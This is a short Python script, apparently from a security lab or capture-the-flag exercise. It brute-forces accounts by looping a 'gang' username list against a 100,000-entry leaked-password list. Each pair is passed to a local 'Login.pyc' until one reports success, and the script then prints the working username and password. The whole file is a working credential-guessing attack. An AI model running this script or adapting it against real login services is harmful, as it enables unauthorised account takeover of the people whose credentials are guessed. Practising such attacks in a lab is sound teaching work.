import subprocess

password_open = open("PwnedPWs100k")
password_read = password_open.read()
password_list = password_read.splitlines()

username_open = open("gang")
username_read = username_open.read()
username_list = username_read.splitlines()

exit_loops = False

if "SkyRedFalcon914" in username_list:
    username_list.remove("SkyRedFalcon914")

if "ForestPurpleFalcon522" in username_list:
    username_list.remove("ForestPurpleFalcon522")

for username in username_list:
    for password in password_list:
        login_try = subprocess.run(["python3", "Login.pyc", username, password], capture_output=True)
        
        if b"successful" in login_try.stdout:
            print(username)
            print(password)
            exit_loops = True
            break
    if exit_loops:
        break
            
#print(password_list)
## login account name: SkyRedFalcon914, ForestPurpleFalcon522



